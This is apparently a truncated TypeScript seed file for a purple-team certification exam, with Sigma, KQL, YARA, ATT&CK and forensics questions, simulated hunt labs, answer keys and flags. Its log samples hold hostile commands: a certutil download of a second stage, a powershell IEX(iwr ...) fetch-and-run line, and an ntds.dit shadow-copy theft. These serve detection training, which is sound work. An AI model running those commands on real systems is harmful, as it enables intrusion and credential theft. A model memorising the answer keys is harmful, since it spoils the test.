import type { ExamSeed } from "./types";

/**
 * RED-401 — Elite Purple Team Analyst Exam.
 * 100 questions: 64 MCQ + 12 multi-select + 14 hands-on scenarios + 10 in-console
 * practical labs = 1,340 points. GCFA/GCDA-grade detection engineering: Sigma and
 * KQL rule craft, ATT&CK mapping, forensic timeline and artifact analysis, malware
 * triage, memory forensics, telemetry engineering, threat-hunting methodology,
 * purple-team operations and adversary emulation.
 */
export const EXAM_RED401: ExamSeed = {
  slug: "red-401",
  name: "Elite Purple Team Analyst Exam",
  cert: "RED Certified Elite Purple Analyst",
  level: "insane",
  brief:
    "RED-401 is the capstone of the detection-engineering track: 100 GCFA/GCDA-grade questions covering Sigma and KQL rule craft, MITRE ATT&CK mapping, forensic timeline analysis, malware triage, telemetry engineering, memory forensics, purple-team validation and adversary-emulation plan review. The exam deliberately mixes knowledge questions, hands-on artifact-analysis scenarios and in-console practical labs where you grep simulated logs, decode payloads, pivot across hosts and audit emulation plans for planted flags. Pass at 70% within 180 minutes to earn the Elite Purple Analyst certification.",
  durationMin: 180,
  passPct: 70,
  xp: 1500,
  questions: [
    // ---- Q1 sigma condition logic ----
    {
      idx: 1,
      type: "mcq",
      domain: "Detection Engineering",
      points: 10,
      prompt:
        "A peer submits this Sigma rule for review:\n\n" +
        "    title: Suspicious Service Install — Scripted Interpreter\n" +
        "    logsource:\n" +
        "      product: windows\n" +
        "      service: security\n" +
        "    detection:\n" +
        "      selection:\n" +
        "        EventID: 7045\n" +
        "        ImagePath|contains:\n" +
        "          - 'powershell'\n" +
        "          - 'cmd.exe'\n" +
        "      filter_benign:\n" +
        "        ServiceName:\n" +
        "          - 'NordwindUpdate'\n" +
        "          - 'BackupSvc'\n" +
        "      condition: selection and filter_benign\n\n" +
        "As written, what does this rule actually match?",
      options: [
        "Only 7045 events that ALSO satisfy the benign filter — the rule alerts exclusively on the services it meant to exclude, so real scripted-interpreter service installs never page anyone.",
        "All 7045 events with scripted-interpreter paths except NordwindUpdate and BackupSvc — the intended behavior.",
        "Every 7045 event regardless of ImagePath, because filter_benign overrides selection.",
        "Nothing — Sigma rejects a condition that references two named selections.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Sigma conditions are boolean expressions over named selections: `selection and filter_benign` demands both, so only the excluded services can ever match. The author needed `selection and not filter_benign`. The rule is perfectly valid Sigma — it deploys, converts and runs while silently inverting intent, which is exactly the class of logic bug that golden-event replay in CI catches and eyeball review routinely misses.",
      },
    },
    // ---- Q2 kerberos password spray ----
    {
      idx: 2,
      type: "mcq",
      domain: "Telemetry & Logging",
      points: 10,
      prompt:
        "Your domain controller's Security log shows:\n\n" +
        "    09:14:02  4771  Kerberos pre-authentication failed  a.becker    10.66.19.44\n" +
        "    09:14:03  4771  Kerberos pre-authentication failed  c.nowak     10.66.19.44\n" +
        "    09:14:03  4771  Kerberos pre-authentication failed  d.hoffmann  10.66.19.44\n" +
        "    ... 60 more lines, every one a DISTINCT account, same source IP ...\n" +
        "    09:15:11  4768  Kerberos TGT requested  m.schmidt  10.66.19.44  (etype 0x12)\n\n" +
        "What does this pattern show, and why are there no 4625 events?",
      options: [
        "A single-account brute force; 4625 is suppressed once the account locks out.",
        "A Kerberos password spray across many accounts — 4771 is the DC's pre-authentication failure event, and 4625 only records NTLM-style/interactive logon failures, so a pure-Kerberos spray never produces it. The trailing 4768 success means one password matched.",
        "An NTLM relay capture in progress; 4771 is emitted by the relay agent, not the DC.",
        "A KDC clock-skew storm from one misconfigured host — distinct accounts with 4771 is the signature.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "One source, one attempt per account, many accounts: that is the definition of password spraying (as opposed to brute force, which hammers one account). Kerberos pre-auth failures land in 4771 on the DC; 4625 belongs to the NTLM/local logon pipeline. The single 4768 with etype 0x12 (AES256) at the end is the payoff event — m.schmidt's password was in the sprayed list, and that account is now the pivot for the rest of the hunt.",
      },
    },
    // ---- Q3 ATT&CK persistence multi ----
    {
      idx: 3,
      type: "multi",
      domain: "MITRE ATT&CK Mapping",
      points: 10,
      prompt:
        "You are seeding a coverage matrix and must tag techniques by primary tactic. Select every technique below whose tactic mapping includes Persistence (select all that apply).",
      options: [
        "T1136.001 — Create Account: Local Account",
        "T1046 — Network Service Discovery",
        "T1547.001 — Registry Run Keys / Startup Folder",
        "T1003.004 — OS Credential Dumping: LSA Secrets",
        "T1053.005 — Scheduled Task/Job: Scheduled Task",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "T1136.001 (local account creation), T1547.001 (Run keys/startup folder) and T1053.005 (scheduled tasks) are core Persistence techniques — T1053 also doubles as Execution. T1046 is Discovery (scanning), and T1003.004 is Credential Access. Mis-tagging tactic on the matrix is how teams end up testing 'persistence coverage' against discovery techniques and shipping a false green scorecard.",
      },
    },
    // ---- Q4 kql has vs contains ----
    {
      idx: 4,
      type: "mcq",
      domain: "Sigma & KQL Hunting",
      points: 10,
      prompt:
        "Two hunts run over the same 800-million-row DeviceProcessEvents window:\n\n" +
        "    A:  DeviceProcessEvents | where ProcessCommandLine contains \"downloadstring\"\n" +
        "    B:  DeviceProcessEvents | where ProcessCommandLine has \"downloadstring\"\n\n" +
        "Which statement about their results and cost is correct?",
      options: [
        "They always return identical rows — has and contains are aliases in KQL.",
        "has is case-sensitive while contains is not, so B silently misses DownloadString.",
        "contains also matches when the fragment is embedded inside a larger token (e.g. `IEXdownloadstring`), while has matches only whole index terms — B resolves in seconds through the inverted index, A degenerates to a full column scan.",
        "contains uses the inverted index, so A is faster despite matching less.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Kusto tokenizes text columns into an inverted index: has matches whole terms (case-insensitively — has_cs is the sensitive variant) and hits that index; contains scans the raw column for substrings, which is dramatically slower at fleet scale. So `IEXdownloadstring` — one token — is invisible to `has \"downloadstring\"` but caught by contains. Rule of thumb: has for whole filenames/hashes/commands, contains only when genuine substring semantics justify the scan.",
      },
    },
    // ---- Q5 PRACTICAL lolbin hunt in evtx export ----
    {
      idx: 5,
      type: "practical",
      domain: "Telemetry & Logging",
      points: 30,
      prompt:
        "IN-CONSOLE LAB — hunt workstation with flattened Windows log exports.",
      brief:
        "Workstation WKS-4412 (user j.mertens) was seen beaconing to fresh infrastructure at 09:20Z. The SOC exported the host's Security and Sysmon logs flat onto the hunt workstation, and anything the intruder downloaded has been pulled into the SOC quarantine directory inside the same tree. You start in the analyst's home directory.",
      task:
        "Hunt the LOLBin execution in the WKS-4412 exports, follow it to the quarantined artifact, and submit the loader build token carried inside that artifact.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "Workstation WKS-4412 (user j.mertens) was seen beaconing to fresh infrastructure at 09:20Z. The SOC exported the host's Security and Sysmon logs flat onto the hunt workstation, and anything the intruder downloaded has been pulled into the SOC quarantine directory inside the same tree. You start in the analyst's home directory.",
        task:
          "Hunt the LOLBin execution in the WKS-4412 exports, follow it to the quarantined artifact, and submit the loader build token carried inside that artifact.",
        format: "rtd{snake_case_words}",
        env: {
          host: "hunt-ws01",
          user: "analyst",
          os: "Ubuntu 22.04 (SOC hunt workstation)",
          motd: "Nordwind Logistics SOC — hunt-ws01 — all data simulated",
          files: {
            "/home/analyst/README.txt":
              "HUNT TICKET NW-4412 (priority 2)\n" +
              "=================================\n" +
              "WKS-4412 (j.mertens) made outbound TLS to a freshly-registered domain\n" +
              "at 09:20Z. Flat log exports from the host are in /var/log/hunt/:\n" +
              "  wks-4412-security.evtx.txt   (Security 4688 process creations)\n" +
              "  wks-4412-sysmon.evtx.txt     (Sysmon operational events)\n" +
              "Anything the intruder fetched was quarantined by the SOC into\n" +
              "/var/log/hunt/quarantine/.\n" +
              "\n" +
              "Working theory: a LOLBin fetched a second stage. Confirm which one,\n" +
              "find the quarantined artifact it produced, and report the loader\n" +
              "build token printed inside that artifact (submission format is the\n" +
              "standard rtd{...} token).",
            "/home/analyst/notes/lolbin-checklist.md":
              "# LOLBin hunting shortlist (internal cheat sheet)\n" +
              "\n" +
              "grep ideas to run against a 4688 export:\n" +
              "  certutil.exe   -urlcache / -verifyctl\n" +
              "  bitsadmin.exe  /transfer\n" +
              "  mshta.exe      http\n" +
              "  regsvr32.exe   /i:http\n" +
              "  rundll32.exe   javascript:\n" +
              "  msiexec.exe    /q /i http\n" +
              "\n" +
              "Reminder: 4688 lines carry the full command line ONLY when the\n" +
              "\"Include command line in process creation events\" policy was on.\n" +
              "Cross-check file writes and hashes in the Sysmon export (EID 11 / 1).",
            "/var/log/hunt/wks-4412-security.evtx.txt":
              "2025-03-11 09:17:02  4688  WINLOGON.EXE   C:\\Windows\\system32\\winlogon.exe\n" +
              "2025-03-11 09:17:05  4688  explorer.exe   C:\\Windows\\explorer.exe\n" +
              "2025-03-11 09:17:41  4688  OUTLOOK.EXE    \"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"\n" +
              "2025-03-11 09:18:12  4688  chrome.exe     \"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" https://mail.nordwind.example\n" +
              "2025-03-11 09:18:44  4688  EXCEL.EXE      \"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" /n \"C:\\Users\\j.mertens\\Downloads\\Invoice_9932.xlsm\"\n" +
              "2025-03-11 09:19:03  4688  cmd.exe        cmd /c del \"C:\\Users\\j.mertens\\Downloads\\Invoice_9932.xlsm\"\n" +
              "2025-03-11 09:19:40  4688  certutil.exe   \"C:\\Windows\\System32\\certutil.exe\" -urlcache -split -f http://cdn-update.nordwind-cdn.example/pkgs/update.cab C:\\ProgramData\\cache\\update.cab\n" +
              "2025-03-11 09:20:02  4688  cmd.exe        cmd.exe /c C:\\ProgramData\\cache\\updchk.exe --install --quiet\n" +
              "2025-03-11 09:20:31  4688  updchk.exe     \"C:\\ProgramData\\cache\\updchk.exe\" --checkin --srv static-cdn.nordwind-logistics.example\n" +
              "2025-03-11 09:21:10  4688  chrome.exe     \"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" https://intranet.nordwind.example\n" +
              "2025-03-11 09:22:45  4688  OneDrive.exe   \"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background\n" +
              "2025-03-11 09:24:02  4688  Teams.exe      \"C:\\Users\\j.mertens\\AppData\\Local\\Microsoft\\Teams\\Teams.exe\"",
            "/var/log/hunt/wks-4412-sysmon.evtx.txt":
              "2025-03-11 09:18:44  EID 1   Image: EXCEL.EXE        Parent: explorer.exe   Hashes: SHA256=7712b0...\n" +
              "2025-03-11 09:19:40  EID 1   Image: certutil.exe     Parent: EXCEL.EXE      Hashes: SHA256=1f0ac3...\n" +
              "2025-03-11 09:19:41  EID 11  FileCreate: C:\\ProgramData\\cache\\update.cab   Image: certutil.exe\n" +
              "2025-03-11 09:19:44  EID 3   NetworkConnect: 10.203.44.9:80   Image: certutil.exe\n" +
              "2025-03-11 09:20:02  EID 5   ProcessTerminate: certutil.exe\n" +
              "2025-03-11 09:20:31  EID 3   NetworkConnect: 10.203.44.9:443  Image: updchk.exe (TLS)\n" +
              "2025-03-11 09:20:34  EID 13  RegistryEvent: SetValue HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\UpdChk = C:\\ProgramData\\cache\\updchk.exe   Image: updchk.exe",
            "/var/log/hunt/quarantine/README.txt":
              "SOC quarantine drop for ticket NW-4412\n" +
              "=====================================\n" +
              "  update.cab  — pulled from C:\\ProgramData\\cache\\ by certutil.exe\n" +
              "                (see Security 4688 @ 09:19:40 and Sysmon EID 11)\n" +
              "  Intake hash: SHA256 4c1f0d9ae2 (matches Sysmon file-create hash)\n" +
              "Detonated in the analysis sandbox: it is NOT a CAB — it is a loader\n" +
              "package with a plaintext build manifest at the end.",
            "/var/log/hunt/quarantine/update.cab":
              ";; nordwind-update package (loader build 4412)\n" +
              ";; fetched via certutil -urlcache — see ticket NW-4412\n" +
              "[stage]\n" +
              "name=updchk\n" +
              "checkin=static-cdn.nordwind-logistics.example:443\n" +
              "build_token=rtd{certutil_urlcache_stage2}\n" +
              ";; the build token doubles as the hunt submission — submit as-is",
            "/home/analyst/.bash_history":
              "ls /var/log/hunt/\n" +
              "grep -i 4688 /var/log/hunt/wks-4412-security.evtx.txt | head\n" +
              "grep -i certutil /var/log/hunt/wks-4412-security.evtx.txt\n" +
              "cat /var/log/hunt/quarantine/README.txt",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{certutil_urlcache_stage2}"],
        explain:
          "The Security 4688 export at 09:19:40 shows certutil.exe with -urlcache -split -f downloading update.cab — the LOLBin delivery. Sysmon EID 11 confirms the file write and EID 3 the connection to 10.203.44.9, then updchk.exe inherits the beacon. The quarantined package's manifest carries the build token. The hunt pattern (grep the 4688 export for the LOLBin checklist, pivot on the artifact path into quarantine) is the standard single-host T1105 chain.",
      },
    },
    // ---- Q6 yara condition semantics ----
    {
      idx: 6,
      type: "mcq",
      domain: "Malware Analysis",
      points: 10,
      prompt:
        "Your YARA rule:\n\n" +
        "    rule CACHEKEEPER_Loader {\n" +
        "      strings:\n" +
        "        $cfg  = \"CFG:\" ascii\n" +
        "        $win  = { 4D 5A 90 00 03 00 00 00 }\n" +
        "        $http = \"WinHttpConnect\" ascii\n" +
        "      condition:\n" +
        "        uint16(0) == 0x5A4D and 2 of ($cfg, $win, $http) and filesize < 200KB\n" +
        "    }\n\n" +
        "A 350 KB quarantined sample starts with MZ and contains all three strings, yet the rule does not match. Why?",
      options: [
        "uint16(0) == 0x5A4D reads the DOS magic in the wrong byte order and never succeeds.",
        "2 of (...) requires at least two occurrences of each listed string, not two distinct strings.",
        "The ascii modifier forbids matching strings in 64-bit PE files.",
        "The filesize clause caps matches at 200KB — the 350KB sample fails that conjunct, so the entire condition is false regardless of the strings.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "YARA conditions are a conjunction: every term must hold. filesize < 200KB is false for the 350KB sample, so the rule cannot match even with all three strings and a valid MZ header. The other explanations are traps: uint16(0) reads little-endian, so MZ (4D 5A) is exactly 0x5A4D — correct as written; 2 of (...) means any two distinct named strings; and ascii is the default narrow-string modifier, valid for any file format.",
      },
    },
    // ---- Q7 powershell telemetry multi ----
    {
      idx: 7,
      type: "multi",
      domain: "Telemetry & Logging",
      points: 10,
      prompt:
        "Your endpoint fleet runs several parallel telemetry pipelines. Select EVERY source that can reveal a PowerShell stager's raw invocation or its de-obfuscated script content (select all that apply).",
      options: [
        "Windows Security EID 4768 — Kerberos service-ticket requests on the DC",
        "PowerShell operational log EID 4104 — script block logging",
        "Windows System log EID 7045 — a service was installed",
        "Windows Security EID 4688 with the command-line auditing policy enabled",
        "Sysmon EID 1 — process creation with parent, full command line and hashes",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "4104 (script block logging) captures de-obfuscated script blocks as PowerShell compiles them; 4688 plus the command-line GPO records the invocation with the encoded blob; Sysmon EID 1 does the same with richer parent/hash context. 4768 is Kerberos ticket telemetry — nothing about process execution — and 7045 only fires when the stager installs itself as a service, which most stagers never do.",
      },
    },
    // ---- Q8 pyramid of pain ----
    {
      idx: 8,
      type: "mcq",
      domain: "Threat Hunting Methodology",
      points: 10,
      prompt:
        "A CTI report on the GREYHOUND cluster hands you: the MD5 of one loader build, two C2 IPs, one staging domain, and a described TTP chain (phishing .xlsm → encoded PowerShell stager → scheduled-task persistence). Your SIEM retains 90 days. What do you hunt with first for durable detection value?",
      options: [
        "The TTP chain — behavioral patterns like Office-spawns-PowerShell survive infrastructure and sample churn; hashes and IPs are usually stale by publication time and domains rotate cheaply for the adversary.",
        "The MD5 — hash equality is the highest-fidelity match possible, so it must be the most valuable.",
        "The C2 IPs — perimeter logs make IP hunting the cheapest query to run.",
        "The staging domain — passive DNS gives months of history to sweep.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "This is the Pyramid of Pain in practice: recompiling a binary changes its hash for free, spinning up new IPs is automated, and a new domain costs pocket change — while changing tradecraft (Office spawning interpreters, encoded stagers, scheduled-task persistence) costs the adversary real development effort. TTP-level hunts hurt the most and stay valid the longest; indicators are still worth sweeping, just not first.",
      },
    },
    // ---- Q9 SCENARIO sigma FP tuning ----
    {
      idx: 9,
      type: "scenario",
      domain: "Detection Engineering",
      points: 20,
      prompt:
        "HANDS-ON — a rule floods on a documented vendor behavior. Tune it without losing the attack.",
      scenario: {
        brief:
          "Your encoded-PowerShell rule is one week from review and already drowning the queue. The vendor of a fleet deployment tool has published KB-8841 confirming its installer's use of encoded PowerShell for a licensing probe.",
        artifacts: [
          {
            name: "sigma rule (active)",
            body:
              "title: Encoded PowerShell Execution\n" +
              "logsource:\n" +
              "  product: windows\n" +
              "  category: process_creation\n" +
              "detection:\n" +
              "  selection:\n" +
              "    Image|endswith: '\\powershell.exe'\n" +
              "    CommandLine|contains|all:\n" +
              "      - ' -enc'\n" +
              "      - '-w hidden'\n" +
              "  condition: selection\n" +
              "level: high\n" +
              "falsepositives:\n" +
              "  - Legitimate software installers (see KB-8841)",
          },
          {
            name: "last night's matching events (3 of 61)",
            body:
              "2025-03-12 11:04:19  powershell.exe   Parent: bpksetup.exe (signed, publisher: Bluepeak Software Ltd.)\n" +
              "  Cmd: powershell.exe -w hidden -enc SQBFAFgAKA...AA==   (fixed-length licensing probe, KB-8841)\n" +
              "\n" +
              "2025-03-12 22:41:03  powershell.exe   Parent: EXCEL.EXE\n" +
              "  Cmd: powershell.exe -w hidden -enc SQBFAFgAKABOAGUAd...tALgBqAHMA   (blob length 908, downloads stage)\n" +
              "\n" +
              "2025-03-12 23:58:44  powershell.exe   Parent: explorer.exe (interactive admin console)\n" +
              "  Cmd: powershell.exe -noexit -Command Get-ADReplicationFailure",
          },
          {
            name: "queue stats",
            body:
              "last 7 days: 427 alerts -> 2 true positives (both Office-parent stagers)\n" +
              "            425 false positives: 422 Bluepeak installer (11:04 daily), 3 misc\n" +
              "analyst feedback: alert is on auto-dismiss for 6 of 8 tier-1 analysts",
          },
        ],
        task:
          "Which change removes the installer false positive without giving up coverage on the stager pattern (event 2)?",
        format: "Pick one option.",
      },
      options: [
        "Drop the '-w hidden' requirement so the rule also catches interactive admin usage — broader is safer.",
        "Time-window the rule to nights and weekends only, when installers don't run.",
        "Exclude executions whose parent is the vendor's signed installer (parent image/publisher context), keeping every other parent — the KB-8841 probe is filtered while the Office-parent stager still fires.",
        "Raise the rule's level from high to critical so the installer alerts get worked faster by tier-1.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The FP has an exact, stable identity: a signed vendor parent. Keying the exclusion on that parent (and documenting it with the KB reference plus a review date) removes 422/425 FPs while leaving the actual attack signal — unusual parents spawning hidden encoded PowerShell — fully intact. Windowing the rule simply opens a daytime blind spot the adversary can live inside; broadening the match makes the queue worse; and severity re-labels noise, it doesn't remove it.",
      },
    },
    // ---- Q10 ntds via shadow copy ----
    {
      idx: 10,
      type: "mcq",
      domain: "MITRE ATT&CK Mapping",
      points: 10,
      prompt:
        "On a domain controller you observe:\n\n" +
        "    vssadmin create shadow /for=C:\n" +
        "    copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy4\\Windows\\NTDS\\ntds.dit C:\\Temp\\\n\n" +
        "Which ATT&CK sub-technique covers exfiltrating the Active Directory database this way?",
      options: [
        "T1003.001 — OS Credential Dumping: LSASS Memory",
        "T1003.003 — OS Credential Dumping: NTDS",
        "T1003.002 — OS Credential Dumping: Security Account Manager",
        "T1003.006 — OS Credential Dumping: DCSync",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Copying ntds.dit (here via a volume shadow copy) is T1003.003 — the NTDS sub-technique — normally paired with reg save of the SYSTEM hive to recover the decryption keys. T1003.006 (DCSync) extracts the same material through the directory-replication protocol without ever touching the file; T1003.002 is the local SAM; T1003.001 is LSASS process memory. The mapping matters operationally: file-copy and replication paths require entirely different detections.",
      },
    },
    // ---- Q11 timestomp $SI vs $FN ----
    {
      idx: 11,
      type: "mcq",
      domain: "Digital Forensics",
      points: 10,
      prompt:
        "An MFT record from an imaged laptop shows:\n\n" +
        "    File: C:\\Users\\j.mertens\\AppData\\Roaming\\svc\\mfc42u.dll\n" +
        "    $STANDARD_INFORMATION:  Created/Modified/Accessed 2019-06-14 09:32:10\n" +
        "    $FILE_NAME:             Created 2025-03-11 08:43:12   Modified 2025-03-11 08:43:12\n" +
        "    USN Change Journal:     2025-03-11 08:43:12  FILE_CREATE  mfc42u.dll\n\n" +
        "What is the defensible conclusion?",
      options: [
        "An old DLL was legitimately restored from a 2019 backup — the USN record shows reinstalls.",
        "The $FILE_NAME timestamps were forged forward to 2025; $STANDARD_INFORMATION is authoritative.",
        "The $STANDARD_INFORMATION times were stomped back to 2019 — $FILE_NAME and the USN create record are kernel-maintained and disagree with them, which is the classic timestomp signature (T1070.006).",
        "The MFT record is corrupt — $SI and $FN timestamps always agree on a healthy volume.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "User-mode APIs (SetFileTime and everything built on it) can rewrite $STANDARD_INFORMATION at will, so attackers backdate it to make malicious files look like old system components. $FILE_NAME is updated by the kernel during create/rename operations and is not writable through normal APIs, and the USN journal independently logged the file's creation at 08:43:12. When $SI predates $FN plus a matching USN create, trust the kernel-side evidence: the file landed in 2025 and was dressed up as 2019.",
      },
    },
    // ---- Q12 process hollowing mechanics ----
    {
      idx: 12,
      type: "mcq",
      domain: "Memory Forensics",
      points: 10,
      prompt:
        "upd.exe was launched from Program Files, is digitally signed, and its command line looks normal — yet memory analysis shows the code executing in its address space is not the binary on disk. Which technique best explains this?",
      options: [
        "DLL injection — a foreign module was LoadLibrary'd into the process.",
        "QueueUserAPC-style thread hijacking of an existing execution thread.",
        "Process masquerading — the executable was renamed to imitate the signed binary.",
        "Process hollowing — the legitimate process was created suspended, its original image unmapped and replaced with a malicious PE before the main thread resumed, so disk image and memory image no longer correspond.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "That exact mismatch — valid signed on-disk binary, different code resident in memory — is the definition of process hollowing (T1055.004). DLL injection would add a module to the process's module list; masquerading changes names, not memory contents; APC abuse hijacks a thread but doesn't replace the whole main image. Detection lives in the discrepancy: private RWX main-module VADs and in-memory PEs that hash differently than their on-disk file.",
      },
    },
    // ---- Q13 atomic test practices multi ----
    {
      idx: 13,
      type: "multi",
      domain: "Purple Team Operations",
      points: 10,
      prompt:
        "You are writing the runbook for tomorrow's atomic-test session against the lab fleet. Select every practice that keeps the run BOTH safe and analytically useful (select all that apply).",
      options: [
        "Temporarily uninstall the EDR on targets so the atomics aren't blocked and can run cleanly.",
        "Execute on isolated, snapshotted lab VMs with the full telemetry pipeline enabled and shipping to the SIEM.",
        "Embed a unique exercise correlation ID (e.g. EX-88) in every artifact the tests create — file names, command lines, task names — so every downstream event is queryable later.",
        "Run the atomics from the team lead's personal domain-admin account to save provisioning time.",
        "Snapshot each target before the session and restore afterwards so runs are repeatable.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "Isolation plus snapshots keeps the blast radius contained and the runs repeatable; the correlation ID turns a noisy exercise into a clean dataset (grep EX-88 and you have exactly what the tests generated). Removing the EDR destroys the very measurement you came for — prevention IS a coverage result — and privileged personal accounts are both an opsec and an attribution disaster: exercise actions must map to a dedicated, tagged identity.",
      },
    },
    // ---- Q14 pslist vs psscan ----
    {
      idx: 14,
      type: "mcq",
      domain: "Memory Forensics",
      points: 10,
      prompt:
        "Volatility 3 output on a memory image:\n\n" +
        "    windows.pslist  -> lists 184 processes (no updchk.exe)\n" +
        "    windows.psscan  -> 187 _EPROCESS objects, including updchk.exe (PPID 2184)\n\n" +
        "What does the presence of updchk.exe in psscan but not pslist mean?",
      options: [
        "updchk.exe was unlinked from the kernel's active process list — or is a terminated leftover — because pslist walks the linked EPROCESS list while psscan pool-scans for _EPROCESS objects anywhere in physical memory, recovering hidden and dead processes.",
        "psscan is unreliable; pslist is always authoritative, so updchk.exe is a parsing artifact.",
        "updchk.exe runs in a different user session and needs a symbol-table switch to see.",
        "The image is corrupted — pslist and psscan must always agree.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "pslist enumerates processes by walking the doubly-linked EPROCESS list the scheduler uses; psscan scans physical memory for _EPROCESS pool signatures. A process present in psscan but absent from pslist was either unlinked (DKOM-style hiding) or terminated but not yet overwritten. Either way it is high-value: dump it, check its parent (here PID 2184 — cross-reference pslist/cmdline), and treat 'psscan minus pslist' as one of the first commands on any image.",
      },
    },
    // ---- Q15 PRACTICAL sigma validation bench ----
    {
      idx: 15,
      type: "practical",
      domain: "Detection Engineering",
      points: 30,
      prompt: "IN-CONSOLE LAB — Sigma validation bench.",
      brief:
        "A junior analyst drafted three candidate Sigma rules for 'suspicious service install with a scripted interpreter' and left them on the detection-engineering bench along with a ground-truth event set captured from DC01. The bench tool only issues a deployment token for a rule that matches every malicious event and zero benign ones.",
      task:
        "Work out which candidate rule correctly separates the malicious 7045 installs from the benign ones, validate it with the bench tool, and submit the deployment token it prints.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "A junior analyst drafted three candidate Sigma rules for 'suspicious service install with a scripted interpreter' and left them on the detection-engineering bench along with a ground-truth event set captured from DC01. The bench tool only issues a deployment token for a rule that matches every malicious event and zero benign ones.",
        task:
          "Work out which candidate rule correctly separates the malicious 7045 installs from the benign ones, validate it with the bench tool, and submit the deployment token it prints.",
        format: "rtd{snake_case_words}",
        env: {
          host: "sigma-lab",
          user: "det-eng",
          os: "Ubuntu 22.04 (detection engineering bench)",
          motd: "SIGMA-LAB — rules are code, validate before deploy",
          files: {
            "/home/det-eng/README.md":
              "# Sigma validation bench (SIGMA-LAB)\n" +
              "\n" +
              "Candidate rules for 'suspicious service install — scripted interpreter':\n" +
              "  /opt/sigma/rules/svc_install_v1.yml\n" +
              "  /opt/sigma/rules/svc_install_v2.yml\n" +
              "  /opt/sigma/rules/svc_install_v3.yml\n" +
              "\n" +
              "Ground-truth events (labeled malicious/benign by the exercise runner):\n" +
              "  /opt/sigma/events/svc-install.jsonl\n" +
              "\n" +
              "Validate with the bench tool (usage also printed by `sigma test`):\n" +
              "  sigma test <rule.yml> /opt/sigma/events/svc-install.jsonl\n" +
              "\n" +
              "PASS = matches ALL malicious events and ZERO benign events.\n" +
              "The bench prints the deployment token only on a passing run.",
            "/opt/sigma/events/svc-install.jsonl":
              "{\"verdict\":\"malicious\",\"EventID\":7045,\"ServiceName\":\"SysmonHelper\",\"ImagePath\":\"powershell.exe -nop -w hidden -enc SQBFAFgA\",\"AccountName\":\"CORP\\\\svc_backup\",\"time\":\"2025-03-10T02:14:00Z\"}\n" +
              "{\"verdict\":\"benign\",\"EventID\":7045,\"ServiceName\":\"NordwindUpdate\",\"ImagePath\":\"\\\"C:\\\\Program Files\\\\Nordwind\\\\Update\\\\nwupdate.exe\\\" -run\",\"AccountName\":\"NT AUTHORITY\\\\SYSTEM\",\"time\":\"2025-03-10T03:10:00Z\"}\n" +
              "{\"verdict\":\"benign\",\"EventID\":7045,\"ServiceName\":\"BackupSvc\",\"ImagePath\":\"\\\"C:\\\\Program Files\\\\Bluepeak Backup\\\\bksvc.exe\\\" /svc\",\"AccountName\":\"NT AUTHORITY\\\\SYSTEM\",\"time\":\"2025-03-10T03:11:00Z\"}\n" +
              "{\"verdict\":\"malicious\",\"EventID\":7045,\"ServiceName\":\"W64Time\",\"ImagePath\":\"cmd.exe /c powershell -c IEX(iwr http://10.203.44.9/s.ps1)\",\"AccountName\":\"CORP\\\\svc_backup\",\"time\":\"2025-03-10T02:15:00Z\"}\n" +
              "{\"verdict\":\"benign\",\"EventID\":7045,\"ServiceName\":\"PrintDeviceConfig\",\"ImagePath\":\"rundll32.exe \\\"C:\\\\ProgramData\\\\prt\\\\prtok.dll\\\",Start\",\"AccountName\":\"CORP\\\\svc_print\",\"time\":\"2025-03-10T04:02:00Z\"}\n" +
              "{\"verdict\":\"benign\",\"EventID\":7040,\"ServiceName\":\"NordwindUpdate\",\"ImagePath\":\"auto\",\"AccountName\":\"NT AUTHORITY\\\\SYSTEM\",\"time\":\"2025-03-10T04:40:00Z\"}",
            "/opt/sigma/rules/svc_install_v1.yml":
              "title: Suspicious Service Install — Scripted Interpreter (v1)\n" +
              "logsource:\n" +
              "  product: windows\n" +
              "  service: security\n" +
              "detection:\n" +
              "  selection:\n" +
              "    EventID: 7045\n" +
              "    ImagePath|contains:\n" +
              "      - 'powershell'\n" +
              "      - 'cmd.exe'\n" +
              "  filter_benign:\n" +
              "    ServiceName:\n" +
              "      - 'NordwindUpdate'\n" +
              "      - 'BackupSvc'\n" +
              "  condition: selection and filter_benign\n" +
              "level: high",
            "/opt/sigma/rules/svc_install_v2.yml":
              "title: Suspicious Service Install — Scripted Interpreter (v2)\n" +
              "logsource:\n" +
              "  product: windows\n" +
              "  service: security\n" +
              "detection:\n" +
              "  selection:\n" +
              "    EventID: 7040\n" +
              "    ImagePath|contains: 'powershell'\n" +
              "  condition: selection\n" +
              "level: high\n" +
              "# note from junior: 7040 is in the same event stream, close enough?",
            "/opt/sigma/rules/svc_install_v3.yml":
              "title: Suspicious Service Install — Scripted Interpreter (v3)\n" +
              "logsource:\n" +
              "  product: windows\n" +
              "  service: security\n" +
              "detection:\n" +
              "  selection:\n" +
              "    EventID: 7045\n" +
              "    ImagePath|contains:\n" +
              "      - 'powershell'\n" +
              "      - 'cmd.exe'\n" +
              "  filter_benign:\n" +
              "    ServiceName:\n" +
              "      - 'NordwindUpdate'\n" +
              "      - 'BackupSvc'\n" +
              "  condition: selection and not filter_benign\n" +
              "level: high",
